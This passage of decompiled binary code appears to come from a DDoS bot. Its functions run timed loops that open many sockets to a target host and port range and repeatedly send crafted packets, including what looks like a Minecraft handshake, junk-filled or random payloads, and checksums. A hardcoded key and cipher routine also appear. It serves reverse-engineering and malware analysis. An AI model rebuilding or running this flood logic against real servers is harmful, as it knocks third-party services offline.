            iVar23 = iVar23 + 1;
            FUN_0004813c(iVar26,&local_1050,0x1000,0x40);
          }
          else {
            iVar5 = iVar31 + -1;
            FUN_0004d814(iVar26);
            *(undefined4 *)(iVar15 + iVar19) = *(undefined4 *)(iVar15 + iVar5 * 4);
            *(undefined4 *)(iVar16 + iVar19) = *(undefined4 *)(iVar16 + iVar5 * 4);
            uVar12 = FUN_00048e30();
            uVar9 = uVar12 & 1;
            if ((int)uVar12 < 0) {
              uVar9 = -uVar9;
            }
            local_16fc = FUN_00046a4c(local_1718[uVar9]);
            iVar19 = FUN_00017178(&local_1700,*(undefined4 *)(param_1 + 0x13cc));
            if (-1 < iVar19) {
              *(int *)(iVar16 + iVar5 * 4) = iVar10;
              uVar3 = DAT_00019618;
              *(int *)(iVar15 + iVar5 * 4) = iVar19;
              FUN_00048c0c(iVar19,&local_16f0,0x46,uVar3);
              FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
              FUN_00048c0c(iVar19,iVar6,iVar8,DAT_00019618);
              iVar5 = iVar31;
            }
          }
          iVar31 = iVar5;
        } while (iVar23 < iVar5);
      }
LAB_0001a434:
    } while (*(char *)(param_1 + 0x14) != '\0');
LAB_00019c20:
    thunk_FUN_00044ac8(iVar16);
    if (iVar5 != 0) {
      piVar11 = (int *)(iVar15 + -4);
      iVar16 = 0;
      do {
        piVar11 = piVar11 + 1;
        iVar16 = iVar16 + 1;
        if (0 < *piVar11) {
          FUN_0004d814();
        }
      } while (iVar5 != iVar16);
    }
  }
  else {
    if (*(char *)(param_1 + 0x28) != '\0') {
      uVar12 = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
      uVar9 = -1 << (0x20 - *(byte *)(param_1 + 0x28) & 0xff);
      uVar22 = uVar12 & uVar9;
      local_1700 = local_1710;
      local_16fc = local_170c;
      uStack_16f8 = local_1708;
      uStack_16f4 = local_1704;
      if (*(char *)(param_1 + 0x14) == '\0') goto LAB_0001a5cc;
      iVar10 = ((~uVar9 | uVar12) - 1) - uVar22;
      iVar31 = iVar30 * 2 + 1;
      iVar5 = 0;
      do {
        uVar36 = FUN_0004d7e4(0);
        iVar23 = (int)((ulonglong)uVar36 >> 0x20);
        uVar9 = (uint)uVar36;
        if ((int)(iVar23 - (iVar18 + (uint)(uVar9 < uVar17))) < 0 ==
            (SBORROW4(iVar23,iVar18) != SBORROW4(iVar23 - iVar18,(uint)(uVar9 < uVar17)))) break;
        if (0 < (int)uVar33) {
          uVar12 = uVar25;
          if ((int)uVar25 < (int)uVar32) {
            uVar3 = FUN_00048e30(uVar9);
            FUN_00042624(uVar3,(uVar32 + 1) - uVar25);
            uVar12 = extraout_r1_04 + uVar25;
          }
          FUN_0004db14(uVar12);
        }
        if (iVar5 < local_1774) {
          uVar3 = FUN_00048e30();
          FUN_000423e4(uVar3,iVar10);
          local_16fc = FUN_00046a4c(extraout_r1_03 + uVar22 + 1);
          iVar23 = FUN_00017178(&local_1700,*(undefined4 *)(param_1 + 0x13cc));
          if (-1 < iVar23) {
            *(int *)(iVar16 + iVar5 * 4) = iVar31;
            *(int *)(iVar15 + iVar5 * 4) = iVar23;
            local_1050 = CONCAT44(4,iVar23);
            iVar19 = FUN_000490fc(&local_1050,1,2000);
            local_1718[0] = 4;
            iVar5 = iVar5 + 1;
            local_171c = 0;
            FUN_00046964(iVar23,1,4,&local_171c,local_1718);
            if ((0 < iVar19) && (local_171c == 0)) {
              FUN_00048c0c(iVar23,&local_16f0,0x46,DAT_00019618);
              FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
              FUN_00048c0c(iVar23,iVar6,iVar8,DAT_00019618);
            }
            goto LAB_00019d8c;
          }
          if (iVar5 != 0) goto LAB_00019d8c;
        }
        else {
LAB_00019d8c:
          iVar19 = 0;
          iVar23 = iVar5;
          do {
            while( true ) {
              iVar27 = *(int *)(iVar15 + iVar19 * 4);
              iVar26 = iVar19 * 4;
              iVar5 = iVar23;
              if (0 < iVar27) break;
LAB_00019ea0:
              iVar19 = iVar19 + 1;
              if (iVar23 <= iVar19) goto LAB_00019eac;
            }
            iVar20 = *(int *)(iVar16 + iVar19 * 4);
            FUN_000170d4(iVar6,iVar30,iVar14,iVar7,iVar20);
            iVar28 = FUN_00048c0c(iVar27,iVar6,iVar8,DAT_00019618);
            if (iVar28 < 0) {
              piVar11 = (int *)FUN_00043ca4();
              if (*piVar11 == 0xb) goto LAB_00019ea0;
            }
            if (iVar8 == iVar28) {
              *(int *)(iVar16 + iVar26) = iVar30 * 2 + iVar20;
              iVar19 = iVar19 + 1;
              FUN_0004813c(iVar27,&local_1050,0x1000,0x40);
            }
            else {
              iVar5 = iVar23 + -1;
              FUN_0004d814(iVar27);
              *(undefined4 *)(iVar15 + iVar26) = *(undefined4 *)(iVar15 + iVar5 * 4);
              *(undefined4 *)(iVar16 + iVar26) = *(undefined4 *)(iVar16 + iVar5 * 4);
              uVar3 = FUN_00048e30();
              FUN_000423e4(uVar3,iVar10);
              local_16fc = FUN_00046a4c(extraout_r1_01 + uVar22 + 1);
              iVar26 = FUN_00017178(&local_1700,*(undefined4 *)(param_1 + 0x13cc));
              if (-1 < iVar26) {
                *(int *)(iVar16 + iVar5 * 4) = iVar31;
                uVar3 = DAT_00019618;
                *(int *)(iVar15 + iVar5 * 4) = iVar26;
                FUN_00048c0c(iVar26,&local_16f0,0x46,uVar3);
                FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
                FUN_00048c0c(iVar26,iVar6,iVar8,DAT_00019618);
                iVar5 = iVar23;
              }
            }
            iVar23 = iVar5;
          } while (iVar19 < iVar5);
        }
LAB_00019eac:
      } while (*(char *)(param_1 + 0x14) != '\0');
      goto LAB_00019c20;
    }
    if (*(char *)(param_1 + 0x14) != '\0') {
      iVar10 = iVar30 * 2 + 1;
      iVar5 = 0;
      do {
        while( true ) {
          uVar36 = FUN_0004d7e4(0);
          iVar31 = (int)((ulonglong)uVar36 >> 0x20);
          uVar9 = (uint)uVar36;
          if ((int)(iVar31 - (iVar18 + (uint)(uVar9 < uVar17))) < 0 ==
              (SBORROW4(iVar31,iVar18) != SBORROW4(iVar31 - iVar18,(uint)(uVar9 < uVar17))))
          goto LAB_00019c20;
          if (0 < (int)uVar33) {
            uVar12 = uVar25;
            if ((int)uVar25 < (int)uVar32) {
              uVar3 = FUN_00048e30(uVar9);
              FUN_00042624(uVar3,(uVar32 + 1) - uVar25);
              uVar12 = extraout_r1_02 + uVar25;
            }
            FUN_0004db14(uVar12);
          }
          if (iVar5 < local_1774) break;
LAB_00019b18:
          iVar23 = 0;
          iVar31 = iVar5;
          do {
            while( true ) {
              iVar26 = *(int *)(iVar15 + iVar23 * 4);
              iVar19 = iVar23 * 4;
              iVar5 = iVar31;
              if (0 < iVar26) break;
LAB_00019c04:
              iVar23 = iVar23 + 1;
              if (iVar31 <= iVar23) goto LAB_00019c10;
            }
            iVar28 = *(int *)(iVar16 + iVar23 * 4);
            FUN_000170d4(iVar6,iVar30,iVar14,iVar7,iVar28);
            iVar27 = FUN_00048c0c(iVar26,iVar6,iVar8,DAT_00019618);
            if (iVar27 < 0) {
              piVar11 = (int *)FUN_00043ca4();
              if (*piVar11 == 0xb) goto LAB_00019c04;
            }
            if (iVar8 == iVar27) {
              *(int *)(iVar16 + iVar19) = iVar30 * 2 + iVar28;
              iVar23 = iVar23 + 1;
              FUN_0004813c(iVar26,&local_1050,0x1000,0x40);
            }
            else {
              iVar5 = iVar31 + -1;
              FUN_0004d814(iVar26);
              *(undefined4 *)(iVar15 + iVar19) = *(undefined4 *)(iVar15 + iVar5 * 4);
              *(undefined4 *)(iVar16 + iVar19) = *(undefined4 *)(iVar16 + iVar5 * 4);
              iVar19 = FUN_00017178(&local_1710,*(undefined4 *)(param_1 + 0x13cc));
              if (-1 < iVar19) {
                *(int *)(iVar16 + iVar5 * 4) = iVar10;
                uVar3 = DAT_00019618;
                *(int *)(iVar15 + iVar5 * 4) = iVar19;
                FUN_00048c0c(iVar19,&local_16f0,0x46,uVar3);
                FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
                FUN_00048c0c(iVar19,iVar6,iVar8,DAT_00019618);
                iVar5 = iVar31;
              }
            }
            iVar31 = iVar5;
          } while (iVar23 < iVar5);
LAB_00019c10:
          if (*(char *)(param_1 + 0x14) == '\0') goto LAB_00019c20;
        }
        iVar31 = FUN_00017178(&local_1710,*(undefined4 *)(param_1 + 0x13cc));
        if (-1 < iVar31) {
          *(int *)(iVar16 + iVar5 * 4) = iVar10;
          *(int *)(iVar15 + iVar5 * 4) = iVar31;
          local_1050 = CONCAT44(4,iVar31);
          iVar23 = FUN_000490fc(&local_1050,1,2000);
          local_1700 = 4;
          local_1718[0] = 0;
          iVar5 = iVar5 + 1;
          FUN_00046964(iVar31,1,4,local_1718,&local_1700);
          if ((0 < iVar23) && (local_1718[0] == 0)) {
            FUN_00048c0c(iVar31,&local_16f0,0x46,DAT_00019618);
            FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
            FUN_00048c0c(iVar31,iVar6,iVar8,DAT_00019618);
          }
          goto LAB_00019b18;
        }
        if (iVar5 != 0) goto LAB_00019b18;
      } while (*(char *)(param_1 + 0x14) != '\0');
      goto LAB_00019c20;
    }
LAB_0001a5cc:
    thunk_FUN_00044ac8(iVar16);
  }
  thunk_FUN_00044ac8(iVar15);
LAB_00019c60:
  thunk_FUN_00044ac8(iVar6);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001a5f4 @ 0001a5f4
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

undefined4 FUN_0001a5f4(int param_1)

{
  byte bVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  byte *pbVar11;
  int *piVar12;
  undefined4 *puVar13;
  byte bVar14;
  undefined1 *puVar15;
  int extraout_r1;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int *piVar19;
  int iVar20;
  undefined1 *puVar21;
  byte *pbVar22;
  uint uVar23;
  undefined4 uVar24;
  uint uVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  uint uVar29;
  uint uVar30;
  int *piVar31;
  int iVar32;
  uint *puVar33;
  int iVar34;
  int *piVar35;
  int *piVar36;
  int iVar37;
  int *piVar38;
  byte *pbVar39;
  bool bVar40;
  bool bVar41;
  undefined4 uVar42;
  longlong lVar43;
  undefined8 uVar44;
  byte *local_32e0;
  uint local_32dc;
  int local_32bc;
  int local_3298;
  undefined1 local_326c [4];
  int local_3268 [2];
  undefined2 local_3260;
  undefined2 local_325e;
  undefined4 local_325c [3];
  undefined1 auStack_3250 [15];
  byte bStack_3241;
  undefined4 local_3240;
  undefined4 local_323c;
  undefined4 local_3238;
  undefined4 local_3234;
  int local_3040 [1024];
  int local_2040;
  undefined4 local_203c;
  byte abStack_204 [17];
  byte abStack_1f3 [439];
  
  if (param_1 != 0) {
    uVar25 = *(uint *)(param_1 + 0x13d4);
    uVar16 = *(uint *)(param_1 + 0x13d8);
    iVar37 = *(int *)(param_1 + 0x13b4);
    if (3 < uVar25) {
      uVar25 = 1;
    }
    if ((int)uVar16 < 1) {
      uVar16 = 0x2fc;
    }
    if (iVar37 < 1) {
      iVar37 = 0x100;
    }
    else if (0x3ff < iVar37) {
      iVar37 = 0x400;
    }
    piVar2 = (int *)FUN_000440f4(iVar37,4);
    iVar3 = FUN_000440f4(iVar37,4);
    piVar4 = (int *)FUN_000440f4(iVar37,4);
    if (piVar4 == (int *)0x0 || (iVar3 == 0 || piVar2 == (int *)0x0)) {
      thunk_FUN_00044ac8(piVar2);
      thunk_FUN_00044ac8(iVar3);
      thunk_FUN_00044ac8(piVar4);
    }
    else {
      FUN_0004acb0(piVar2,0xff,iVar37 * 4);
      if (uVar25 == 2) {
        puVar13 = (undefined4 *)thunk_FUN_000459e4(0x480);
        if (puVar13 == (undefined4 *)0x0) {
          uVar42 = 0;
        }
        else {
          *puVar13 = DAT_0001b120;
          *(undefined1 *)(puVar13 + 1) = 8;
          FUN_0004acb0((int)puVar13 + 5,0x41,0x400);
          *(undefined1 *)((int)puVar13 + 0x405) = 0x99;
          *(short *)((int)puVar13 + 0x406) = (short)DAT_0001b124;
          uVar42 = DAT_0001b128;
        }
      }
      else {
        puVar13 = (undefined4 *)0x0;
        uVar42 = 0;
      }
      uVar5 = FUN_0004d7e4(0);
      uVar6 = FUN_0004d8b4();
      *(uint *)(DAT_0001b0ec + 0x1a6fc) = uVar6 ^ uVar5;
      lVar43 = FUN_0004d7e4(0);
      uVar5 = *(uint *)(param_1 + 0x10);
      if (uVar5 == 0) {
        uVar5 = 0x1e;
      }
      iVar26 = (int)(lVar43 + (ulonglong)uVar5 >> 0x20);
      iVar27 = *(int *)(param_1 + 0x10f8);
      iVar28 = iVar27;
      if (iVar27 < 1) {
        iVar28 = 1;
      }
      uVar7 = FUN_00048128(*(undefined2 *)(param_1 + 2));
      uVar17 = *(uint *)(param_1 + 0x1100);
      uVar6 = *(uint *)(param_1 + 0x10fc);
      if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar7) {
        uVar6 = uVar7;
      }
      uVar29 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
      uVar30 = uVar17 & ~((int)uVar17 >> 0x1f);
      if (*(char *)(param_1 + 0x14) != '\0') {
        bVar41 = 2 < uVar25;
        bVar40 = uVar25 == 3;
        if (!bVar40) {
          bVar41 = uVar25 != 0;
        }
        uVar18 = uVar17;
        if (!bVar41 || (bVar40 || uVar25 == 1)) {
          uVar18 = 1;
        }
        if (bVar41 && (!bVar40 && uVar25 != 1)) {
          uVar18 = 0;
        }
        if (uVar25 == 1) {
          bVar14 = 1;
        }
        else {
          bVar14 = 2;
        }
        piVar19 = (int *)(iVar3 + -4);
        piVar38 = piVar19 + iVar37;
        do {
          uVar44 = FUN_0004d7e4(0);
          iVar9 = (int)((ulonglong)uVar44 >> 0x20);
          uVar8 = (uint)uVar44;
          bVar41 = uVar8 < (uint)(lVar43 + (ulonglong)uVar5);
          if ((int)(iVar9 - (iVar26 + (uint)bVar41)) < 0 ==
              (SBORROW4(iVar9,iVar26) != SBORROW4(iVar9 - iVar26,(uint)bVar41))) break;
          if (0 < (int)uVar17) {
            uVar23 = uVar30;
            if ((int)uVar30 < (int)uVar29) {
              uVar24 = FUN_00048e30(uVar8);
              FUN_00042624(uVar24,(uVar29 + 1) - uVar30);
              uVar23 = extraout_r1 + uVar30;
            }
            FUN_0004db14(uVar23);
          }
          local_32bc = DAT_0001b0f0;
          local_3298 = 0;
          do {
            local_32dc = uVar7;
            do {
              if (iVar27 < 2) {
                local_325c[0] = *(undefined4 *)(param_1 + 4);
              }
              else {
                local_325c[0] = *(undefined4 *)(param_1 + 0x10b8 + local_3298 * 4);
              }
              local_3260 = 2;
              local_325e = FUN_00046a70(local_32dc & 0xffff);
              FUN_00046adc(2,local_325c,auStack_3250,0x10);
              piVar31 = piVar19;
              piVar35 = piVar2;
              piVar12 = piVar4;
LAB_0001a8fc:
              do {
                piVar31 = piVar31 + 1;
                if (*piVar31 == 0) {
                  iVar9 = FUN_00048d70(2,1,0);
                  if (-1 < iVar9) {
                    FUN_00043d08(iVar9,4,0x800);
                    local_2040 = 1;
                    FUN_00048c60(iVar9,1,2,&local_2040,4);
                    FUN_00048c60(iVar9,6,1,&local_2040,4);
                    FUN_000464d0(iVar9,&local_3260,0x10);
                    *piVar35 = iVar9;
                    *piVar31 = 1;
                    iVar9 = FUN_0004d7e4(0);
                    piVar35 = piVar35 + 1;
                    *piVar12 = iVar9;
                    piVar12 = piVar12 + 1;
                    if (piVar38 == piVar31) break;
                    goto LAB_0001a8fc;
                  }
                }
                piVar35 = piVar35 + 1;
                piVar12 = piVar12 + 1;
              } while (piVar38 != piVar31);
              iVar9 = FUN_0004d7e4(0);
              piVar31 = piVar19;
              piVar35 = piVar2;
              piVar12 = piVar4;
              do {
                while ((piVar31 = piVar31 + 1, *piVar31 == 1 && (2 < iVar9 - *piVar12))) {
                  FUN_0004d814(*piVar35);
                  *piVar35 = -1;
                  piVar12 = piVar12 + 1;
                  piVar35 = piVar35 + 1;
                  *piVar31 = 0;
                  if (piVar38 == piVar31) goto LAB_0001aa1c;
                }
                piVar12 = piVar12 + 1;
                piVar35 = piVar35 + 1;
              } while (piVar38 != piVar31);
LAB_0001aa1c:
              iVar20 = 0;
              piVar31 = piVar19;
              iVar9 = 0;
              do {
                piVar31 = piVar31 + 1;
                iVar34 = iVar9;
                if (*piVar31 == 1) {
                  (&local_203c)[iVar9 * 2 + -1] = piVar2[iVar20];
                  local_3040[iVar9] = iVar20;
                  iVar34 = iVar9 + 1;
                  *(undefined2 *)(&local_203c + iVar9 * 2) = 4;
                }
                iVar20 = iVar20 + 1;
                iVar9 = iVar34;
              } while (piVar38 != piVar31);
              piVar31 = piVar19;
              piVar35 = piVar2;
              uVar8 = DAT_0001b0f4;
              if (0 < iVar34) {
                piVar36 = &local_2040;
                FUN_000490fc(piVar36,iVar34,1);
                iVar9 = 0;
                piVar12 = local_3040;
                do {
                  if ((*(ushort *)((int)piVar36 + 6) & 4) != 0) {
                    iVar20 = *piVar12;
                    local_3240 = 4;
                    FUN_00046964(piVar2[iVar20],1,4,local_3268,&local_3240);
                    uVar24 = 2;
                    if (local_3268[0] != 0) {
                      FUN_0004d814(piVar2[iVar20]);
                      uVar24 = 0;
                      piVar2[iVar20] = -1;
                    }
                    *(undefined4 *)(iVar3 + iVar20 * 4) = uVar24;
                  }
                  iVar9 = iVar9 + 1;
                  piVar36 = piVar36 + 2;
                  piVar12 = piVar12 + 1;
                  uVar8 = DAT_0001b0f4;
                } while (iVar34 != iVar9);
              }
              do {
                piVar31 = piVar31 + 1;
                if (*piVar31 == 2) {
                  iVar9 = *piVar35;
                  if (uVar18 == 0) {
LAB_0001aa98:
                    if (puVar13 != (undefined4 *)0x0 && uVar25 == 2) {
                      FUN_0001729c(iVar9,puVar13,uVar42);
                    }
                  }
                  else {
                    puVar15 = auStack_3250;
                    if (*(char *)(param_1 + local_32bc) != '\0') {
                      puVar15 = (undefined1 *)(param_1 + local_32bc);
                    }
                    uVar10 = FUN_0004b000(puVar15);
                    local_3240 = local_3240 & 0xffffff00;
                    uVar23 = uVar16;
                    if ((uVar16 & 0xffffff80) == 0) {
                      puVar21 = (undefined1 *)((int)&local_3240 + 1);
                      local_32e0 = (byte *)0x3;
                      iVar20 = 2;
                    }
                    else {
                      pbVar11 = (byte *)&local_3240;
                      iVar34 = 0;
                      do {
                        iVar20 = iVar34;
                        bVar1 = (byte)uVar23;
                        uVar23 = uVar23 >> 7;
                        pbVar11 = pbVar11 + 1;
                        *pbVar11 = bVar1 | 0x80;
                        iVar34 = iVar20 + 1;
                      } while ((uVar23 & 0xffffff80) != 0);
                      puVar21 = (undefined1 *)((int)&local_3240 + iVar20 + 2);
                      local_32e0 = (byte *)(iVar20 + 4);
                      iVar20 = iVar20 + 3;
                    }
                    *puVar21 = (char)uVar23;
                    pbVar11 = (byte *)((int)&local_3240 + iVar20);
                    uVar23 = uVar10;
                    if ((uVar10 & 0xffffff80) != 0) {
                      pbVar39 = &bStack_3241 + iVar20;
                      do {
                        bVar1 = (byte)uVar23;
                        uVar23 = uVar23 >> 7;
                        pbVar22 = pbVar39 + (2 - (int)pbVar11);
                        pbVar39 = pbVar39 + 1;
                        *pbVar39 = bVar1 | 0x80;
                      } while ((uVar23 & 0xffffff80) != 0);
                      pbVar11 = pbVar11 + (int)pbVar22;
                      local_32e0 = local_32e0 + (int)pbVar22;
                    }
                    *pbVar11 = (byte)uVar23;
                    FUN_0004a5cc((byte *)((int)&local_3240 + (int)local_32e0),puVar15,uVar10);
                    local_32e0 = local_32e0 + uVar10;
                    *(byte *)((int)&local_3240 + (int)local_32e0) = (byte)(local_32dc >> 8);
                    *(byte *)((int)&local_3240 + (int)(local_32e0 + 1)) = (byte)local_32dc;
                    *(byte *)((int)&local_3240 + (int)(local_32e0 + 2)) = bVar14;
                    FUN_0001729c(iVar9,&local_3240,local_32e0 + 3);
                    if (uVar25 == 1) {
                      local_326c[0] = 0;
                      iVar20 = 0x32;
                      local_3268[0] = CONCAT31(local_3268[0]._1_3_,1);
                      while( true ) {
                        iVar34 = FUN_00048c0c(iVar9,local_3268,1,0x4000);
                        if (0 < iVar34) break;
                        if (((iVar34 == 0) || (piVar12 = (int *)FUN_00043ca4(), *piVar12 != 0xb)) ||
                           (iVar20 = iVar20 + -1, iVar20 == 0)) goto LAB_0001ae74;
                        local_3240 = 0;
                        local_323c = 0;
                        local_3234 = 0;
                        local_3238 = DAT_0001b11c;
                        FUN_0004d7c0(&local_3240);
                      }
                      iVar20 = 0x32;
                      while( true ) {
                        iVar34 = FUN_00048c0c(iVar9,local_326c,1,0x4000);
                        if ((((0 < iVar34) || (iVar34 == 0)) ||
                            (piVar12 = (int *)FUN_00043ca4(), *piVar12 != 0xb)) ||
                           (iVar20 = iVar20 + -1, iVar20 == 0)) break;
                        local_3240 = 0;
                        local_323c = 0;
                        local_3234 = 0;
                        local_3238 = DAT_0001b11c;
                        FUN_0004d7c0(&local_3240);
                      }
LAB_0001ae74:
                      uVar44 = FUN_0004d7e4(0);
                      local_3238 = CONCAT31(local_3238._1_3_,(char)uVar44);
                      local_323c = CONCAT31(CONCAT12((char)((ulonglong)uVar44 >> 8),
                                                     CONCAT11((char)((ulonglong)uVar44 >> 0x10),
                                                              (char)((ulonglong)uVar44 >> 0x18))),
                                            (char)((ulonglong)uVar44 >> 0x20));
                      local_3240 = CONCAT13((char)((ulonglong)uVar44 >> 0x28),
                                            CONCAT12((char)((ulonglong)uVar44 >> 0x30),
                                                     CONCAT11((char)((ulonglong)uVar44 >> 0x38),1)))
                      ;
                      FUN_0001729c(iVar9,&local_3240,9);
                    }
                    else {
                      if (uVar25 == 0) {
                        uVar23 = *(int *)(DAT_0001b10c + 0x1ada0) * DAT_0001b100 + 0x3039;
                        iVar34 = uVar23 + (uint)((ulonglong)DAT_0001b110 * (ulonglong)uVar23 >> 0x22
                                                ) * -0xd + 3;
                        iVar20 = 0;
                        pbVar11 = (byte *)&local_3240;
                        do {
                          iVar20 = iVar20 + 1;
                          uVar23 = uVar23 * DAT_0001b100 + 0x3039;
                          iVar32 = (int)((ulonglong)uVar23 * (ulonglong)uVar8 >> 0x20);
                          *pbVar11 = *(byte *)(DAT_0001b114 + 110000 +
                                              uVar23 + (iVar32 + (uVar23 - iVar32 >> 1) >> 5) *
                                                       -0x3f);
                          pbVar11 = pbVar11 + 1;
                        } while (iVar20 < iVar34);
                        *(byte *)((int)&local_3240 + iVar34) = 0;
                        puVar33 = (uint *)(DAT_0001b118 + 0x1ae20);
                      }
                      else {
                        if (uVar25 != 3) goto LAB_0001aa98;
                        uVar23 = *(int *)(DAT_0001b0f8 + 0x1ac48) * DAT_0001b100 + 0x3039;
                        uVar10 = (uint)((ulonglong)DAT_0001b104 * (ulonglong)uVar23 >> 0x20);
                        iVar20 = 0;
                        iVar34 = (uVar23 - ((uVar10 & 0xfffffff0) + (uVar10 >> 4))) + 0x14;
                        pbVar11 = (byte *)&local_3240;
                        do {
                          iVar20 = iVar20 + 1;
                          uVar23 = uVar23 * DAT_0001b100 + 0x3039;
                          iVar32 = (int)((ulonglong)uVar23 * (ulonglong)uVar8 >> 0x20);
                          *pbVar11 = *(byte *)(DAT_0001b0fc + 0x1ac50 +
                                              uVar23 + (iVar32 + (uVar23 - iVar32 >> 1) >> 5) *
                                                       -0x3f);
                          pbVar11 = pbVar11 + 1;
                        } while (iVar20 < iVar34);
                        *(byte *)((int)&local_3240 + iVar34) = 0;
                        puVar33 = (uint *)(DAT_0001b108 + 0x1acc8);
                      }
                      *puVar33 = uVar23;
                      FUN_00017420(iVar9,&local_3240,uVar16);
                    }
                  }
                  FUN_0004d814(iVar9);
                  *piVar31 = 0;
                  *piVar35 = -1;
                }
                piVar35 = piVar35 + 1;
              } while (piVar38 != piVar31);
              local_32dc = local_32dc + 1;
            } while ((int)local_32dc <= (int)uVar6);
            local_3298 = local_3298 + 1;
            local_32bc = local_32bc + 0x100;
          } while (iVar28 != local_3298);
        } while (*(char *)(param_1 + 0x14) != '\0');
      }
      piVar19 = piVar2 + -1;
      piVar38 = piVar19 + iVar37;
      do {
        piVar19 = piVar19 + 1;
        if (*piVar19 != -1) {
          FUN_0004d814();
        }
      } while (piVar19 != piVar38);
      thunk_FUN_00044ac8(piVar2);
      thunk_FUN_00044ac8(iVar3);
      thunk_FUN_00044ac8(piVar4);
      thunk_FUN_00044ac8(puVar13);
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001b12c @ 0001b12c
// ---------------------------------------------------------

uint FUN_0001b12c(ushort *param_1,int param_2)

{
  uint uVar1;
  ushort *puVar2;
  uint uVar4;
  ushort *puVar3;
  
  if (param_2 < 2) {
    uVar4 = 0;
  }
  else {
    uVar1 = param_2 - 2U >> 1;
    uVar4 = 0;
    puVar2 = param_1;
    do {
      puVar3 = puVar2 + 1;
      uVar4 = uVar4 + *puVar2;
      puVar2 = puVar3;
    } while (puVar3 != param_1 + uVar1 + 1);
    param_2 = (param_2 - 2U) + uVar1 * -2;
    param_1 = param_1 + uVar1 + 1;
  }
  if (param_2 == 1) {
    uVar4 = uVar4 + (byte)*param_1;
  }
  uVar4 = (uVar4 & 0xffff) + (uVar4 >> 0x10);
  return ~(uVar4 + (uVar4 >> 0x10)) & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0001b19c @ 0001b19c
// ---------------------------------------------------------

uint FUN_0001b19c(ushort *param_1,uint param_2,uint param_3,uint param_4,byte param_5)

{
  int iVar1;
  uint uVar2;
  ushort *puVar3;
  ushort *puVar4;
  
  iVar1 = FUN_00046a70(param_2 & 0xffff);
  uVar2 = iVar1 + (param_4 & DAT_0001b258) + (param_4 >> 0x10) + (uint)param_5 * 0x100 +
                  (DAT_0001b258 & param_3) + (param_3 >> 0x10);
  if (1 < param_2) {
    puVar3 = (ushort *)((int)param_1 + (param_2 - 2 & 0xfffffffe) + 2);
    do {
      puVar4 = param_1 + 1;
      uVar2 = uVar2 + *param_1;
      param_1 = puVar4;
    } while (puVar4 != puVar3);
    param_2 = param_2 & 1;
    param_1 = puVar3;
  }
  if (param_2 != 0) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0001b25c @ 0001b25c
// ---------------------------------------------------------

void FUN_0001b25c(undefined1 *param_1)

{
  *param_1 = 0xc9;
  param_1[1] = 0x6f;
  param_1[2] = 0x23;
  param_1[3] = 0x29;
  param_1[4] = 0x28;
  param_1[5] = 0xba;
  param_1[6] = 0x85;
  param_1[8] = 0x27;
  param_1[7] = 0xa9;
  param_1[9] = 0xac;
  param_1[10] = 0x24;
  param_1[0x10] = 0xa9;
  param_1[0xb] = 0x16;
  param_1[0xc] = 0xfe;
  param_1[0x12] = 0xd2;
  param_1[0xd] = 0xa8;
  param_1[0xe] = 0xcb;
  param_1[0x14] = 0xa1;
  param_1[0xf] = 0x10;
  param_1[0x11] = 0x2e;
  param_1[0x16] = 0xee;
  param_1[0x13] = 0x7d;
  param_1[0x15] = 0x48;
  param_1[0x19] = 0xde;
  param_1[0x18] = 0xa5;
  param_1[0x1a] = 0xe1;
  param_1[0x1b] = 0x71;
  param_1[0x17] = 0x52;
  param_1[0x1c] = 0x52;
  param_1[0x1d] = 0xc6;
  param_1[0x1e] = 0x96;
  param_1[0x1f] = 0xe5;
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001b358 @ 0001b358
// ---------------------------------------------------------

void FUN_0001b358(uint *param_1,uint *param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  byte *pbVar13;
  uint uVar14;
  byte *pbVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  uint uVar29;
  byte *pbVar30;
  byte *pbVar31;
  uint local_cc;
  uint local_c8;
  uint local_c4;
  uint local_c0;
  int local_b8;
  uint local_b0;
  uint local_ac;
  undefined4 local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  uint local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  byte *pbVar32;
  
  uVar1 = *param_1;
  uVar2 = param_1[1];
  uVar3 = param_1[2];
  uVar4 = param_1[3];
  uVar5 = param_1[4];
  uVar6 = param_1[5];
  uVar7 = param_1[6];
  uVar8 = param_1[7];
  uVar9 = *param_2;
  uVar10 = param_2[1];
  uVar11 = param_2[2];
  if (param_5 != 0) {
    local_b0 = 0;
    local_ac = 0;
    do {
      local_b8 = 10;
      local_40 = uVar7;
      local_54 = uVar2;
      local_58 = uVar1;
      uVar17 = DAT_0001bb30;
      local_34 = uVar9;
      uVar19 = local_b0;
      local_2c = uVar11;
      uVar23 = DAT_0001bb24;
      uVar25 = DAT_0001bb28;
      uVar26 = DAT_0001bb2c;
      local_4c = uVar4;
      local_44 = uVar6;
      local_cc = uVar3;
      local_c8 = uVar5;
